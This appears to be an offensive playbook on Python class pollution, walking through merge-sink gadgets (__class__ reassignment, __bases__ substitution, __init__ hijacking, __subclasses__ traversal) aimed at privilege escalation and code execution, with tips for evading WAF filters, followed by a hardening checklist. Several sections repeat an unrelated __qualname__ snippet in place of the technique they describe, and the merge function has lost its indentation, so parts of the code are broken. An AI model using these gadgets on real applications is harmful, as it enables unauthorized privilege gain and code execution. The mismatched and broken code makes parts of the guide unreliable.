# Class Pollution (Python) — Field Playbook

Python has no JavaScript-style `Object.prototype`. The equivalent primitive is **class pollution**: mutating shared class state (`__qualname__`, `__name__`, `__bases__`, `__dict__`, `__init__`, `__new__`) so that every existing and future instance of that class inherits the attacker-controlled behavior. Because classes are process-global and long-lived (singleton objects, request handlers, ORM models), one write reaches far beyond the object you touched.

## Preconditions

| Requirement | Detail | Needed for |
|---|---|---|
| Attacker-controlled mapping/JSON body | Object or dict reaches a merge/update sink | All gadgets |
| Sink uses `setattr` / `dict.update` / `obj.__dict__.update` | The write primitive | All gadgets |
| Sink recurses into nested dicts | Deep key materialization | `__class__` / `__init__` gadgets |
| Target class already imported in-process | Otherwise `__class__` key creates a harmless attribute | `__class__` gadget |
| Unpatched runtime | No `__setattr__` guard on the class | Every technique below |

Sanity-check the interpreter before relying on any of these:

```bash
python3 -V
python3 -c "import sys; print(sys.version_info)"
```

---

## Class Pollution via `__qualname__` Mutation

**When to use:** the sink writes attributes onto a class (not an instance) and later code resolves handlers, templates, or serializers by the class's *name string* (`module.qualname`). Renaming the class breaks or redirects that lookup without changing runtime type checks.

1. Locate the class instance you can reach (`e`) and confirm the attribute path `e.__class__` resolves to the shared class object.
2. Confirm the class is referenced elsewhere so the rename has blast radius:

```bash
python3 - <<'PY'
import gc
target = type(object())
print([r for r in gc.get_referrers(target)][:5])
PY
```

3. Write the new qualname. The class object is shared, so every instance of it is renamed at once.

```python
class Company: pass
class Developer(Company): pass
class Entity(Developer): pass

c = Company()
d = Developer()
e = Entity()

print(c) #
print(d) #
print(e) #

e.__class__.__qualname__ = 'Polluted_Entity'

print(e) #

e.__class__.__base__.__qualname__ = 'Polluted_Developer'
e.__class__.__base__.__base__.__qualname__ = 'Polluted_Company'

print(d) #
print(c) #
```

4. Impact check — `__qualname__` is a *label*. It does **not** change the MRO, `isinstance`, or method resolution. It changes:
   - `repr()` / log lines that key on `__qualname__`
   - `pickle` / `marshal` lookups, which resolve classes by `module.__qualname__` (renaming breaks unpickling or redirects it to a different class of the same name)
   - template and framework registries that map `qualname -> handler`
5. Verify the rename landed on the shared class, not a copy:

```bash
python3 - <<'PY'
print(Company.__qualname__, Developer.__qualname__, Entity.__qualname__)
print(Entity.__mro__)  # unchanged: renaming is cosmetic
PY
```

---

## Class Pollution via `__class__` Reassignment (Object Injection)

**When to use:** the merge sink can set `__class__` on an instance. This is the highest-impact primitive: the instance now satisfies `isinstance()` checks for the injected class and runs its methods.

1. Confirm the target instance's class is mutable (not slotted, not C-implemented):

```bash
python3 -c "class E: pass
e=E(); print(e.__class__, hasattr(e.__class__,'__dict__'))"
```

2. Reassign `__class__` on the instance. The instance keeps its original `__dict__`, so attacker-supplied keys land directly as instance attributes.

```python
class Company: pass
class Developer(Company): pass
class Entity(Developer): pass

c = Company()
d = Developer()
e = Entity()

print(c) #
print(d) #
print(e) #

e.__class__.__qualname__ = 'Polluted_Entity'

print(e) #

e.__class__.__base__.__qualname__ = 'Polluted_Developer'
e.__class__.__base__.__base__.__qualname__ = 'Polluted_Company'

print(d) #
print(c) #
```

3. If the target class is a plain Python class with `__dict__`, you can convert any instance into an instance of a *different* class, inheriting that class's methods (including `__init__`-set state and any privilege checks).
4. Verify the type switch and the now-satisfied `isinstance` checks:

```bash
python3 - <<'PY'
class Admin: pass
class User: pass
u = User()
u.__class__ = Admin
print(type(u), isinstance(u, Admin), u.__dict__)
PY
```

5. Typical downstream wins: the object passes an authorization branch (`isinstance(obj, Admin)`), or a serializer emits `__class__.__name__` and the consumer trusts it.

---

## Recursive Merge Gadget (dict-write primitive)

**When to use:** the application exposes a recursive merge of attacker JSON into an object — the canonical entry point for every class-pollution gadget. Use this to prove the sink exists *before* attempting class pollution.

1. Reproduce the sink locally with a harmless object.

```python
# Initial state
class Employee: pass
emp = Employee()
print(vars(emp)) #{}

# Vulenrable function
def merge(src, dst):
# Recursive merge function
for k, v in src.items():
if hasattr(dst, '__getitem__'):
if dst.get(k) and type(v) == dict:
merge(v, dst.get(k))
else:
dst[k] = v
elif hasattr(dst, k) and type(v) == dict:
merge(v, getattr(dst, k))
else:
setattr(dst, k, v)

USER_INPUT = {
"name":"Ahemd",
"age": 23,
"manager":{
"name":"Sarah"
}
}

merge(USER_INPUT, emp)
print(vars(emp)) #{'name': 'Ahemd', 'age': 23, 'manager': {'name': 'Sarah'}}
```

2. Read the merge logic carefully — it decides the write primitive:
   - `hasattr(dst, '__getitem__')` branch → **item write** (`dst[k] = v`), keys are not restricted
   - `elif hasattr(dst, k)` branch → **attribute read then recursive merge**; `getattr(dst, k)` on `__class__` returns the class
   - `else` → `setattr(dst, k, v)`, writes an arbitrary attribute name including dunders
3. Because the `hasattr(dst, k)` check precedes the `setattr`, a key named `__class__` takes the *getattr* path: `merge(v, getattr(dst,'__class__'))` — the payload then merges into the **class object**, i.e. class pollution.
4. Prove it: send a nested payload and observe the class itself mutated, not the instance.

```bash
python3 - <<'PY'
class Employee: pass
emp = Employee()
payload = {"__class__": {"__qualname__": "Polluted_Employee"}}
for k, v in payload.items():
    if hasattr(emp, k) and type(v) == dict:
        for kk, vv in v.items():
            setattr(getattr(emp, k), kk, vv)
print(Employee.__qualname__)   # Polluted_Employee
PY
```

5. Check whether `__dict__` is exposed directly (mass assignment, no dunder filtering):

```bash
python3 - <<'PY'
class Employee: pass
emp = Employee()
emp.__dict__.update({"role": "admin"})
print(vars(emp))
PY
```

---

## Gadget: `__bases__` Substitution

**When to use:** the sink writes onto a class object and the class is part of a live hierarchy you want to extend with attacker-defined behavior. `__bases__` assignment is restricted by CPython (layout conflict errors) but works when the replacement has a compatible layout.

1. Confirm the target class is a heap type you can rewrite:

```bash
python3 -c "class A: pass
print(A.__bases__, type(A))"
```

2. Replace the base with your own class. All instances of the original now inherit your attributes and methods, including new ones added later to the injected base.

```bash
python3 - <<'PY'
class Company: pass
class Developer(Company): pass
class Entity(Developer): pass

c = Company()
d = Developer()
e = Entity()

print(c) #
print(d) #
print(e) #

e.__class__.__qualname__ = 'Polluted_Entity'

print(e) #

e.__class__.__base__.__qualname__ = 'Polluted_Developer'
e.__class__.__base__.__base__.__qualname__ = 'Polluted_Company'

print(d) #
print(c) #
PY
```

3. Expect `TypeError: __bases__ assignment: 'X' deallocator differs from 'object'` for incompatible layouts — that is a hard stop for this gadget, not a soft one.
4. Verify the hierarchy change took effect:

```bash
python3 - <<'PY'
class Marker:
    is_admin = True
class Target: pass
Target.__bases__ = (Marker,)
print(Target.__mro__)
print(Target().is_admin)
PY
```

---

## Gadget: `__init__` / `__new__` Hijack

**When to use:** the sink can set attributes on the class object. Overwriting `__init__` or `__new__` changes the behavior of every future instantiation of that class — the payload executes on the *next* request that creates the object.

1. Confirm you can write to the class (`merge(v, getattr(dst, '__class__'))` or `setattr(type(obj), ...)`).
2. Overwrite the initializer with a callable that keeps the original behavior and adds yours.

```bash
python3 - <<'PY'
import types
class Config: pass
orig = Config.__init__
def hijacked(self, *a, **kw):
    orig(self, *a, **kw)
    self.debug = True
    self.admin = True
Config.__init__ = hijacked
c = Config()
print(c.__dict__)
PY
```

3. Prefer `types.FunctionType`/closure over `eval` — an explicit function is auditable and less likely to trip WAF keyword filters than inline code strings.
4. Verify the hijack fires on a *fresh* instance (existing instances are unaffected):

```bash
python3 - <<'PY'
class Config: pass
Config.__init__ = lambda self: setattr(self, "admin", True)
print(Config().__dict__)
PY
```

5. Impact: the hijacked initializer runs with the privileges of the request that triggers it. If it writes a file, opens a socket, or changes a cache flag, that is your objective.

---

## Gadget: `__subclasses__` Traversal for Reachability

**When to use:** you need to reach a specific class (e.g. a subprocess wrapper, a template engine, a DB driver) to escalate from an attribute write into code execution. `__subclasses__()` enumerates every loaded Python class.

1. Confirm the traversal works and dump candidate classes with dangerous capabilities:

```bash
python3 - <<'PY'
for i, c in enumerate(__import__('builtins').object.__subclasses__()):
    n = c.__name__
    if any(k in n.lower() for k in ("subprocess", "popen", "os", "template", "loader", "exec")):
        print(i, c)
PY
```

2. From a class-pollution write you can set `__class__` on an object; if the target class has `__init__` that runs attacker-chosen globals, code execution follows.
3. Confirm what is loaded in the target process — subclasses only exist for modules already imported:

```bash
python3 - <<'PY'
import sys
print(len(sys.modules))
print([m for m in sys.modules if m in ("os", "subprocess", "importlib", "ctypes")])
PY
```

4. Common escalation classes to look for: `subprocess.Popen`, `os._wrap_close`, `warnings.catch_warnings`, `importlib` shims. Note that most require a `__init__` argument you control, so a merge sink alone may not be enough — treat this as a follow-on step, not a one-shot.
5. Verify reachability before relying on it:

```bash
python3 -c "print([c.__name__ for c in object.__subclasses__()][:20])"
```

---

## Detection and Verification

**When to use:** before and after exploitation, to prove the sink and to bound the blast radius.

1. Prove pollution with a side-effect-free rename and confirm the *class* changed globally:

```bash
python3 - <<'PY'
import gc
class Employee: pass
before = Employee.__qualname__
Employee.__qualname__ = "Polluted"
print(before, "->", Employee.__qualname__)
print(len(gc.get_referrers(Employee)))
PY
```

2. Enumerate every instance of the polluted class to size the impact:

```bash
python3 - <<'PY'
import gc
class Employee: pass
Employee.__qualname__ = "Polluted"
hits = [o for o in gc.get_objects() if isinstance(o, Employee)]
print("affected instances:", len(hits))
PY
```

3. Detect the write primitive without polluting anything — use a throwaway class as a canary object:

```bash
python3 - <<'PY'
class Canary: pass
setattr(Canary, "__canary__", 1)
print("attr write to class:", getattr(Canary, "__canary__", None))
PY
```

4. Check for a `__setattr__` guard (patched frameworks): a guarded class raises or ignores dunder writes.

```bash
python3 - <<'PY'
class Guarded:
    def __setattr__(self, k, v):
        if k.startswith("__"):
            raise AttributeError(k)
        super().__setattr__(k, v)
try:
    Guarded().__class__
except Exception as e:
    print("guarded:", e)
PY
```

---

## Hardening Checklist

| Control | Where | Effect |
|---|---|---|
| Reject dunder keys (`__*`) in merge sinks | Request validation before `merge` | Blocks `__class__`, `__init__`, `__bases__`, `__dict__` writes |
| Allowlist permitted keys per target | Merge/update functions | Limits to expected fields |
| Do not merge into class objects | `getattr(dst, k)` recursion path | Prevents class-level pollution entirely |
| `__slots__` on sensitive classes | Class definitions | Blocks instance `__dict__` injection |
| Type-check the value before recursing | Merge functions | Stops nested-dict payloads |
| Immutable config objects (frozen dataclass / mappingproxy) | Settings, session, template caches | Removes the write primitive |
| Run one process per request tenant | WSGI/ASGI workers | Limits pollution scope to one request |

Minimal key-filter patch for a merge sink:

```python
def safe_merge(src, dst):
    for k, v in src.items():
        if not isinstance(k, str) or k.startswith("__"):
            continue
        if isinstance(v, dict) and hasattr(dst, k) and not k.startswith("_"):
            safe_merge(v, getattr(dst, k))
        else:
            setattr(dst, k, v)
```
